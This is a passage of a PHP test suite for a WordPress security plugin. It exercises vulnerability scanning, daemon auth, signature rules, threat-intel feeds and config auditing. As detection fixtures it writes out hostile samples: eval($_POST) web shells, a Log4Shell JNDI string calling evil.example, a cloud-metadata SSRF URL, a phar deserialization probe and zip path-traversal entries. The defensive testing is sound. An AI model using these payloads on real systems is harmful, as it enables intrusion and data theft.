    assert(in_array('custom-hit.php', $yara_files, true));
    assert(!in_array('safe.php', $yara_files, true));

    // 6E. VulnerabilityScanner CVE Operator Evaluation & Fixture Scanning
    $sample_vulns = [
        [
            'name'     => 'Demo Plugin Arbitrary Code Execution',
            'operator' => [
                'min_version'  => '2.0.0',
                'min_operator' => 'ge',
                'max_version'  => '2.1.0',
                'max_operator' => 'lt',
                'unfixed'      => '0',
            ],
            'impact'   => [
                'cvss3' => [
                    'score'    => 9.8,
                    'severity' => 'critical',
                ],
            ],
            'source'   => [
                [
                    'id'   => 'CVE-2026-0001',
                    'name' => 'CVE-2026-0001',
                    'link' => 'https://www.cve.org/CVERecord?id=CVE-2026-0001',
                ],
            ],
        ],
    ];

    $eval_vuln = VulnerabilityScanner::evaluate_vulnerabilities('2.0.5', $sample_vulns);
    assert(count($eval_vuln) === 1);
    assert($eval_vuln[0]['severity'] === 'critical');
    assert($eval_vuln[0]['cve'] === 'CVE-2026-0001');
    assert($eval_vuln[0]['fixed_in'] === '2.1.0');

    $eval_patched = VulnerabilityScanner::evaluate_vulnerabilities('2.1.0', $sample_vulns);
    assert($eval_patched === []);

    // Seed core version + demo-plugin metadata and cached WPVulnerability JSON responses
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($tmp_wp . '/wp-includes/version.php', "<?php\n\$wp_version = '6.7.1';\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $tmp_web . '/app/plugins/demo-plugin/demo-plugin.php',
        "<?php\n/**\n * Plugin Name: Demo Plugin\n * Version: 2.0.5\n */\n"
    );

    $cve_cache_dir = $smart_storage . '/' . VulnerabilityScanner::CACHE_DIR;
    wp_mkdir_p($cve_cache_dir);
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $cve_cache_dir . '/core-6.7.1.json',
        FileIntegrity::simd_encode([
            'error' => 0,
            'data'  => [
                'vulnerability' => [
                    [
                        'name'     => 'Core High Severity Issue',
                        'operator' => [
                            'min_version'  => '6.7.0',
                            'min_operator' => 'ge',
                            'max_version'  => '6.7.2',
                            'max_operator' => 'lt',
                            'unfixed'      => '0',
                        ],
                        'impact'   => [
                            'cvss3' => ['score' => 7.5, 'severity' => 'high'],
                        ],
                        'source'   => [
                            ['id' => 'CVE-2026-0002', 'link' => 'https://www.cve.org/CVERecord?id=CVE-2026-0002'],
                        ],
                    ],
                    [
                        'name'     => 'Already Patched Core Issue',
                        'operator' => [
                            'max_version'  => '6.7.1',
                            'max_operator' => 'lt',
                            'unfixed'      => '0',
                        ],
                        'impact'   => [
                            'cvss3' => ['score' => 5.0, 'severity' => 'medium'],
                        ],
                        'source'   => [
                            ['id' => 'CVE-2026-0003'],
                        ],
                    ],
                ],
            ],
        ])
    );
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $cve_cache_dir . '/plugin-demo-plugin.json',
        FileIntegrity::simd_encode([
            'error' => 0,
            'data'  => [
                'vulnerability' => $sample_vulns,
            ],
        ])
    );

    $cve_report = VulnerabilityScanner::scan([
        'storage_dir' => $smart_storage,
        'save_report' => true,
    ]);
    assert($cve_report['wp_version'] === '6.7.1');
    assert($cve_report['counts']['total'] === 2);
    assert($cve_report['counts']['critical'] === 1);
    assert($cve_report['counts']['high'] === 1);
    assert($cve_report['counts']['medium'] === 0);
    assert($cve_report['counts']['low'] === 0);

    $loaded_cve = VulnerabilityScanner::get_last_report($smart_storage);
    assert(is_array($loaded_cve));
    assert($loaded_cve['counts'] === $cve_report['counts']);
    assert(count($loaded_cve['findings']) === 2);

    // 7. Pure-PHP shell compliance: external shell execution is always disabled
    $disabled = FileIntegrity::get_disabled_functions();
    assert(is_array($disabled));

    $shell_caps = FileIntegrity::get_shell_capabilities();
    assert($shell_caps['can_shell'] === false);
    assert($shell_caps['preferred'] === '');
    assert($shell_caps['can_background_cli'] === false);
    assert(is_array($shell_caps['direct']));
    foreach (['proc_open', 'exec', 'popen', 'shell_exec', 'passthru', 'system', 'pcntl_fork', 'pcntl_exec'] as $fn_key) {
        assert(array_key_exists($fn_key, $shell_caps['direct']));
        assert(is_bool($shell_caps['direct'][$fn_key]));
    }
    assert($shell_caps['loopback_capable'] === true);
    assert(is_array($shell_caps['disabled_functions']));
    assert(FileIntegrity::is_shell_available() === false);
    assert(FileIntegrity::spawn_detached_command('echo disabled') === false);
    $shell_rc = 0;
    assert(FileIntegrity::run_shell_command('echo disabled', $shell_rc) === null);
    assert($shell_rc === 1);
    assert(MalwareScanner::detect_clamav()['available'] === false);

    // 6G. ScannerDaemon status, HMAC loopback auth, autostart guard, CLI loop, and Unix socket IPC
    $daemon_storage = $tmp_root . '/daemon_storage';
    $daemon_root    = $smart_root . '/scan';

    // Status & capabilities on fresh storage directory
    $daemon_status = ScannerDaemon::get_status($daemon_storage);
    assert(is_array($daemon_status));
    assert($daemon_status['state'] === 'stopped');
    assert($daemon_status['running'] === false);
    assert(in_array($daemon_status['recommended_tier'], ['cli_daemon', 'loopback_worker', 'cron_slice'], true));
    assert(is_array($daemon_status['capabilities']));
    assert(is_string($daemon_status['php_cli']));

    // HMAC loopback signature & tamper rejection
    $now   = time();
    $nonce = bin2hex(random_bytes(8));
    $sig   = ScannerDaemon::sign_loopback_params($now, $nonce, $daemon_storage);
    assert(is_string($sig) && strlen($sig) === 64);
    assert(ScannerDaemon::verify_loopback_params($now, $nonce, $sig, $daemon_storage) === true);
    assert(ScannerDaemon::verify_loopback_params($now, $nonce, 'bad_' . substr($sig, 4), $daemon_storage) === false);
    assert(ScannerDaemon::verify_loopback_params($now, $nonce . '_tampered', $sig, $daemon_storage) === false);
    assert(ScannerDaemon::verify_loopback_params($now - 300, $nonce, $sig, $daemon_storage) === false);
    $expired_sig = ScannerDaemon::sign_loopback_params($now - 300, $nonce, $daemon_storage);
    assert(ScannerDaemon::verify_loopback_params($now - 300, $nonce, $expired_sig, $daemon_storage) === false);

    $bad_tick = ScannerDaemon::handle_loopback_tick([
        'ts'              => $now,
        'nonce'           => $nonce,
        'sig'             => 'bad',
        'storage_dir'     => $daemon_storage,
        'skip_http_flush' => true,
    ]);
    assert($bad_tick['success'] === false);
    assert($bad_tick['code'] === 403);

    $good_tick = ScannerDaemon::handle_loopback_tick([
        'ts'              => $now,
        'nonce'           => $nonce,
        'sig'             => $sig,
        'storage_dir'     => $daemon_storage,
        'project_root'    => $daemon_root,
        'skip_http_flush' => true,
    ]);
    assert($good_tick['success'] === true);
    $tick_status = ScannerDaemon::get_status($daemon_storage);
    assert($tick_status['tier'] === 'loopback_worker');

    // Autostart disabled guard (ensure_running)
    $GLOBALS['juslintek_test_options']['juslintek_security_settings']['daemon_autostart'] = 0;
    $ensure_disabled = ScannerDaemon::ensure_running($daemon_storage, $daemon_root);
    assert($ensure_disabled['started'] === false);
    assert(($ensure_disabled['reason'] ?? '') === 'disabled_or_stopped');

    // Bounded CLI loop + detached bin/daemon-worker.php + Unix socket IPC
    if (FileIntegrity::is_shell_available() && '' !== ScannerDaemon::get_php_cli_binary()) {
        ScannerDaemon::run_cli_loop([
            'project_root' => $daemon_root,
            'storage_dir'  => $daemon_storage,
            'max_cycles'   => 1,
        ]);

        $loop_status = ScannerDaemon::get_status($daemon_storage);
        assert($loop_status['locked'] === false);
        assert($loop_status['running'] === false);
        assert((int) ($loop_status['cycles'] ?? 0) === 1);
        assert(in_array($loop_status['state'], ['stopped', 'recycling'], true));
        assert(!empty($loop_status['heartbeat_at']));

        $GLOBALS['juslintek_test_options']['juslintek_security_settings']['daemon_autostart'] = 1;
        $start_res = ScannerDaemon::start($daemon_storage, true, $daemon_root);
        assert($start_res['success'] === true);
        assert($start_res['tier'] === 'cli_daemon');

        $live_status = ScannerDaemon::get_status($daemon_storage);
        for ($i = 0; $i < 15; ++$i) {
            $has_pid  = (int) ($live_status['pid'] ?? 0) > 0;
            $has_sock = @file_exists($daemon_storage . '/' . ScannerDaemon::SOCKET_FILE); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- Standalone CLI test fixture/stub.
            if ($live_status['running'] && $has_pid && $has_sock) {
                break;
            }
            usleep(100000);
            $live_status = ScannerDaemon::get_status($daemon_storage);
        }
        assert($live_status['running'] === true);
        assert((int) ($live_status['pid'] ?? 0) > 0);

        $second_start = ScannerDaemon::start($daemon_storage, true, $daemon_root);
        assert(!empty($second_start['already_running']));

        if (@file_exists($daemon_storage . '/' . ScannerDaemon::SOCKET_FILE)) { // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- Standalone CLI test fixture/stub.
            $pong = ScannerDaemon::send_socket_command('ping', $daemon_storage);
            assert(is_array($pong) && !empty($pong['pong']));
        }

        $stop_res = ScannerDaemon::stop($daemon_storage, true);
        assert($stop_res['success'] === true);
        assert(@file_exists($daemon_storage . '/' . ScannerDaemon::STOP_FILE)); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- Standalone CLI test fixture/stub.
        assert(!empty($stop_res['status']['stop_requested']));
        assert($stop_res['status']['autostart'] === false);
        assert(($GLOBALS['juslintek_test_options']['juslintek_security_settings']['daemon_autostart'] ?? null) === 0);

        $stopped_status = ScannerDaemon::get_status($daemon_storage);
        for ($i = 0; $i < 20; ++$i) {
            if ($stopped_status['running'] === false) {
                break;
            }
            usleep(100000);
            $stopped_status = ScannerDaemon::get_status($daemon_storage);
        }
        assert($stopped_status['running'] === false);
    }

    // 6H. Live progress callback, mid-scan stop_file abort, modern attack rules, and ThreatIntel
    $live_dir    = $tmp_root . '/live_prog';
    $stop_marker = $tmp_root . '/live_stop.flag';
    wp_mkdir_p($live_dir);

    for ($i = 1; $i <= 25; ++$i) {
        // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
        file_put_contents(sprintf('%s/clean-%02d.php', $live_dir, $i), "<?php\nreturn {$i};\n");
    }
    for ($i = 1; $i <= 5; ++$i) {
        // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
        file_put_contents(sprintf('%s/evil-%02d.php', $live_dir, $i), "<?php\neval(\$_POST['payload_{$i}']);\n");
    }

    $progress_calls    = 0;
    $progress_payloads = [];
    $live_scan         = MalwareScanner::scan($live_dir, [
        'project_root'      => $live_dir,
        'storage_dir'       => $smart_storage,
        'deep'              => false,
        'fetch_checksums'   => false,
        'use_yara'          => false,
        'save_report'       => false,
        'stop_file'         => $stop_marker,
        'progress_callback' => static function (array $prog) use (&$progress_calls, &$progress_payloads, $stop_marker): void {
            ++$progress_calls;
            $progress_payloads[] = $prog;
            if ($progress_calls >= 1 && !empty($prog['live_findings']) && !file_exists($stop_marker)) {
                // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
                file_put_contents($stop_marker, 'stop');
            }
        },
    ]);

    assert($progress_calls >= 1, 'Expected progress_callback to be invoked during live scan.');
    assert($live_scan['aborted'] === true, 'Expected scan to abort mid-run when stop_file is created.');
    assert($live_scan['scanned'] < 30, 'Expected mid-scan abort to stop before scanning all 30 files.');
    $saw_live_finding = false;
    foreach ($progress_payloads as $payload) {
        assert(array_key_exists('phase', $payload));
        assert(array_key_exists('current_file', $payload));
        assert(array_key_exists('scanned', $payload));
        assert(array_key_exists('skipped_verified', $payload));
        assert(array_key_exists('live_findings', $payload) && is_array($payload['live_findings']));
        if (!empty($payload['live_findings'])) {
            $saw_live_finding = true;
        }
    }
    assert($saw_live_finding === true, 'Expected at least one progress payload to include live_findings.');

    // New SignatureFeed malware & request attack patterns
    $mw_by_id = [];
    foreach (SignatureFeed::get_malware_rules($smart_storage) as $mw_rule) {
        if (isset($mw_rule['id'])) {
            $mw_by_id[(string) $mw_rule['id']] = $mw_rule;
        }
    }
    $mw_probe_samples = [
        'mw_user_ini_prepend'             => 'auto_prepend_file = /tmp/evil.php',
        'mw_mb_ereg_eval'                 => "mb_ereg_replace('.*', \$_POST['x'], '', 'e')",
        'mw_phar_deserialization_wrapper' => "file_exists('phar://' . \$_GET['file'])",
    ];
    foreach ($mw_probe_samples as $rule_id => $sample_code) {
        assert(isset($mw_by_id[$rule_id]), "Missing malware rule {$rule_id}");
        assert(SignatureFeed::is_safe_regex($mw_by_id[$rule_id]['pattern']) === true);
        assert(1 === preg_match($mw_by_id[$rule_id]['pattern'], $sample_code), "Rule {$rule_id} did not match expected sample.");
    }
    assert(in_array('ini', $mw_by_id['mw_user_ini_prepend']['extensions'], true));

    $req_by_id = [];
    foreach (SignatureFeed::get_request_rules($smart_storage) as $req_rule) {
        if (isset($req_rule['id'])) {
            $req_by_id[(string) $req_rule['id']] = $req_rule;
        }
    }
    $req_probe_samples = [
        'req_log4shell_jndi'         => '${jndi:ldap://evil.example/a}',
        'req_ssrf_cloud_imds'        => 'http://169.254.169.254/latest/meta-data/',
        'req_wp_user_enum_priv_esc'  => '/wp-json/wp/v2/users {"role":"administrator"}',
        'req_ssti_template_probe'    => '{{7*7}}',
    ];
    foreach ($req_probe_samples as $rule_id => $sample_req) {
        assert(isset($req_by_id[$rule_id]), "Missing request rule {$rule_id}");
        assert(SignatureFeed::is_safe_regex($req_by_id[$rule_id]['pattern']) === true);
        assert(1 === preg_match($req_by_id[$rule_id]['pattern'], $sample_req), "Request rule {$rule_id} did not match sample.");
    }

    // ThreatIntel offline integration & KEV enrichment
    $intel_storage = $tmp_root . '/intel_storage';
    wp_mkdir_p($intel_storage);

    $kev_json = FileIntegrity::simd_encode([
        'catalogVersion'  => '2026.12.03',
        'vulnerabilities' => [
            [
                'cveID'                      => 'CVE-2026-0001',
                'vendorProject'              => 'Demo',
                'product'                    => 'Demo Plugin',
                'vulnerabilityName'          => 'Demo Plugin Arbitrary Code Execution',
                'dateAdded'                  => '2026-12-01',
                'knownRansomwareCampaignUse' => 'Known',
                'dueDate'                    => '2026-12-15',
            ],
        ],
    ]);
    $kev_res = ThreatIntel::refresh_kev($intel_storage, $kev_json);
    assert($kev_res['ok'] === true);
    assert($kev_res['count'] === 1);
    assert(ThreatIntel::get_status($intel_storage)['kev_count'] === 1);

    $kev_map = ThreatIntel::get_kev_map($intel_storage);
    assert(isset($kev_map['CVE-2026-0001']));
    assert($kev_map['CVE-2026-0001']['ransomware'] === 'Known');

    $intel_cve_cache = $intel_storage . '/' . VulnerabilityScanner::CACHE_DIR;
    wp_mkdir_p($intel_cve_cache);
    copy($cve_cache_dir . '/core-6.7.1.json', $intel_cve_cache . '/core-6.7.1.json');
    copy($cve_cache_dir . '/plugin-demo-plugin.json', $intel_cve_cache . '/plugin-demo-plugin.json');

    $intel_cve_report = VulnerabilityScanner::scan([
        'storage_dir' => $intel_storage,
        'save_report' => false,
    ]);
    assert($intel_cve_report['kev_matches'] >= 1);
    assert(($intel_cve_report['counts']['kev_matches'] ?? 0) >= 1);
    $kev_finding = null;
    foreach ($intel_cve_report['findings'] as $cve_finding) {
        if (($cve_finding['cve'] ?? '') === 'CVE-2026-0001') {
            $kev_finding = $cve_finding;
            break;
        }
    }
    assert(is_array($kev_finding));
    assert($kev_finding['cisa_kev'] === true);
    assert($kev_finding['ransomware_use'] === 'Known');

    $shodan_priv = ThreatIntel::lookup_shodan_ip('192.168.1.1');
    assert($shodan_priv['ok'] === false);
    $shodan_loop = ThreatIntel::lookup_shodan_ip('127.0.0.1');
    assert($shodan_loop['ok'] === false);

    $wp_news = ThreatIntel::fetch_wp_security_news(
        $intel_storage,
        '<rss><channel><item><title>WP 6.7 Security</title><link>https://wordpress.org/news/2026/sec</link><description>Test</description></item></channel></rss>'
    );
    assert($wp_news['ok'] === true);
    assert($wp_news['count'] === 1);
    assert($wp_news['items'][0]['title'] === 'WP 6.7 Security');
    assert($wp_news['items'][0]['link'] === 'https://wordpress.org/news/2026/sec');

    $darknet = ThreatIntel::fetch_darknet_intel(
        'example.com',
        $intel_storage,
        [
            'recent'      => [
                [
                    'post_title' => 'Victim',
                    'group_name' => 'akira',
                    'claim_url'  => 'http://secret.onion/x',
                    'country'    => 'LT',
                ],
            ],
            'domain_hits' => [],
        ]
    );
    assert($darknet['ok'] === true);
    assert(count($darknet['recent_victims']) === 1);
    assert($darknet['recent_victims'][0]['post_title'] === 'Victim');
    assert($darknet['recent_victims'][0]['group'] === 'akira');
    assert($darknet['recent_victims'][0]['country'] === 'LT');
    assert(!array_key_exists('claim_url', $darknet['recent_victims'][0]));
    assert(!str_contains(FileIntegrity::simd_encode($darknet), '.onion'));

    $public_ips = ThreatIntel::fetch_public_ip_feeds(
        100,
        [
            'spamhaus_drop'    => "192.0.2.0/24 ; SBL\ninvalid-line\n",
            'emerging_threats' => "198.51.100.5\n# comment\n",
        ]
    );
    assert($public_ips['ips'] === ['192.0.2.0/24', '198.51.100.5']);
    assert(($public_ips['sources']['spamhaus_drop']['count'] ?? 0) === 1);
    assert(($public_ips['sources']['emerging_threats']['count'] ?? 0) === 1);

    if (class_exists('ZipArchive')) {
        $traversal_zip_path = $tmp_root . '/yara-traversal.zip';
        $bad_zip            = new \ZipArchive();
        assert(true === $bad_zip->open($traversal_zip_path, \ZipArchive::CREATE | \ZipArchive::OVERWRITE));
        $bad_zip->addFromString('../evil/yara-rules-core.yar', 'rule EvilTraversal { condition: true }');
        $bad_zip->close();

        $traversal_res = ThreatIntel::sync_yara_forge($intel_storage, $traversal_zip_path);
        assert($traversal_res['ok'] === false);
        assert(ThreatIntel::get_yara_forge_rules_path($intel_storage) === null);

        $sample_zip_path = $tmp_root . '/yara-forge-core.zip';
        $valid_yar_rule  = "rule TestForgeRule {\n    strings:\n        \$a = \"evil_marker\"\n    condition:\n        \$a\n}\n";
        $good_zip        = new \ZipArchive();
        assert(true === $good_zip->open($sample_zip_path, \ZipArchive::CREATE | \ZipArchive::OVERWRITE));
        $good_zip->addFromString('../../evil/yara-rules-core.yar', 'rule EvilTraversal { condition: true }');
        $good_zip->addFromString('packages/core/yara-rules-core.yar', $valid_yar_rule);
        $good_zip->close();

        $yf_res = ThreatIntel::sync_yara_forge($intel_storage, $sample_zip_path);
        assert($yf_res['ok'] === true);
        assert(!empty($yf_res['yar_path']) && is_file($yf_res['yar_path']));
        // phpcs:ignore WordPress.WP.AlternativeFunctions.file_get_contents_file_get_contents -- Standalone CLI test fixture/stub.
        assert(file_get_contents($yf_res['yar_path']) === $valid_yar_rule);
        $yf_active_path = ThreatIntel::get_yara_forge_rules_path($intel_storage);
        assert(is_string($yf_active_path) && is_file($yf_active_path));
    }

    // 6I. ConfigAuditor server/config inspection, secret safety, ThreatIntel news stream, and AI fallback
    $cfg_root    = $tmp_root . '/cfg_audit';
    $cfg_storage = $cfg_root . '/storage';
    wp_mkdir_p($cfg_root . '/web/app');
    wp_mkdir_p($cfg_storage);

    $secret_marker = 'MY_SUPER_SECRET_DB_PASS_12345';
    $wp_cfg_path   = $cfg_root . '/wp-config.php';
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents(
        $wp_cfg_path,
        "<?php\ndefine('DB_PASSWORD', '{$secret_marker}');\n"
    );
    @chmod($wp_cfg_path, 0644); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged,WordPress.WP.AlternativeFunctions.file_system_operations_chmod -- Standalone CLI test fixture/stub.
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($cfg_root . '/.env', "APP_SECRET={$secret_marker}\n");
    // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_file_put_contents -- Standalone CLI test fixture/stub.
    file_put_contents($cfg_root . '/web/app/debug.log', "[03-Dec-2026] Notice: sample debug line\n");

    $cfg_audit = ConfigAuditor::run($cfg_root, $cfg_storage);
    assert($cfg_audit['verdict'] === 'action_required');
    assert(($cfg_audit['counts']['total'] ?? 0) >= 15);
    assert(is_array($cfg_audit['good']) && !empty($cfg_audit['good']));
    assert(is_array($cfg_audit['needs_improvement']) && !empty($cfg_audit['needs_improvement']));

    $improve_ids = array_column($cfg_audit['needs_improvement'], 'id');
    assert(in_array('wp_config_permissions', $improve_ids, true), 'Expected wp_config_permissions in needs_improvement.');
    assert(in_array('exposed_debug_log', $improve_ids, true), 'Expected exposed_debug_log in needs_improvement.');
    assert(in_array('exposed_dotfiles_backups', $improve_ids, true), 'Expected exposed_dotfiles_backups in needs_improvement.');

    $ai_prompt_ctx = ConfigAuditor::build_safe_ai_prompt_context($cfg_audit);
    assert('' !== trim($ai_prompt_ctx));
    assert(!str_contains($ai_prompt_ctx, $secret_marker), 'AI prompt context must never leak secrets.');
    $audit_json = function_exists('wp_json_encode')
        ? (string) wp_json_encode($cfg_audit)
        : (string) json_encode($cfg_audit); // phpcs:ignore WordPress.WP.AlternativeFunctions.json_encode_json_encode -- Standalone CLI test fixture/stub.
    assert(!str_contains($audit_json, $secret_marker), 'ConfigAuditor report JSON must never leak secrets.');

    $composer_json = FileIntegrity::simd_encode([
        [
            'ghsa_id'         => 'GHSA-test-1234-5678',
            'cve_id'          => 'CVE-2026-4242',
            'severity'        => 'high',
            'summary'         => 'Remote code execution in demo/package',
            'html_url'        => 'https://github.com/advisories/GHSA-test-1234-5678',
            'published_at'    => '2026-12-03T10:00:00Z',
            'vulnerabilities' => [
                [
                    'package' => ['name' => 'demo/package'],
                ],
            ],
        ],
    ]);
    $composer_res = ThreatIntel::fetch_php_composer_advisories($cfg_storage, $composer_json);
    assert($composer_res['ok'] === true);
    assert($composer_res['count'] === 1);
    assert($composer_res['items'][0]['package'] === 'demo/package');

    $php_atom = '<?xml version="1.0" encoding="utf-8"?>'
        . '<feed xmlns="http://www.w3.org/2005/Atom">'
        . '<title>PHP: Hypertext Preprocessor</title>'
        . '<entry>'
        . '<title>PHP 8.3.15 Security Release</title>'
        . '<link rel="alternate" href="https://www.php.net/releases/8_3_15.php"/>'
        . '<updated>2026-12-02T12:00:00+00:00</updated>'
        . '<summary>Fixes security vulnerabilities in PHP 8.3.</summary>'
        . '</entry>'
        . '<entry>'
        . '<title>Oversized Trailing Entry</title>'
        . '<link rel="alternate" href="https://www.php.net/releases/8_3_0.php"/>'
        . '<updated>2026-11-01T12:00:00+00:00</updated>'
        . '<summary>' . str_repeat('P', 270000) . '</summary>'
        . '</entry>'
        . '</feed>';
    $php_news_res = ThreatIntel::fetch_php_releases_news($cfg_storage, $php_atom);
    assert($php_news_res['ok'] === true);
    assert($php_news_res['count'] === 1);
    assert($php_news_res['items'][0]['title'] === 'PHP 8.3.15 Security Release');

    $cisa_rss = '<rss version="2.0"><channel>'
        . '<item>'
        . '<title>CISA Alert AA26-337A: Critical PHP Edge Exploitation</title>'
        . '<link>https://www.cisa.gov/news-events/alerts/2026/12/03/aa26-337a</link>'
        . '<pubDate>Thu, 03 Dec 2026 09:00:00 +0000</pubDate>'
        . '<description>CISA warns of active exploitation in edge appliances.</description>'
        . '</item>'
        . '</channel></rss>';
    $cisa_res = ThreatIntel::fetch_cisa_advisories($cfg_storage, $cisa_rss);
    assert($cisa_res['ok'] === true);
    assert($cisa_res['count'] === 1);
    assert(str_contains($cisa_res['items'][0]['title'], 'AA26-337A'));

    $all_stream = ThreatIntel::get_news_stream($cfg_storage, 'all', 15);
    assert(count($all_stream) === 3);
    $stream_cats = array_column($all_stream, 'category');
    assert(in_array('php', $stream_cats, true));
    assert(in_array('incident', $stream_cats, true));
    foreach ($all_stream as $stream_item) {
        assert(!empty($stream_item['recommendation']), 'Each news stream item must include a non-empty recommendation.');
        $item_url = (string) ($stream_item['url'] ?? '');
        assert('' !== $item_url && str_starts_with($item_url, 'https://'), 'News stream item url must be clean HTTPS.');
    }

    $php_stream = ThreatIntel::get_news_stream($cfg_storage, 'php', 10);
    assert(count($php_stream) === 2);
    foreach ($php_stream as $php_item) {
        assert($php_item['category'] === 'php');
    }

    $GLOBALS['juslintek_test_options']['juslintek_security_settings']['ai_provider'] = 'none';
    $ai_disabled = ThreatIntel::generate_ai_summary($cfg_audit, $cfg_storage);
    assert($ai_disabled['ok'] === false);
    assert($ai_disabled['configured'] === false);

    echo "All security engine assertions passed!\n";
} finally {
    rm_rf($tmp_root);
}
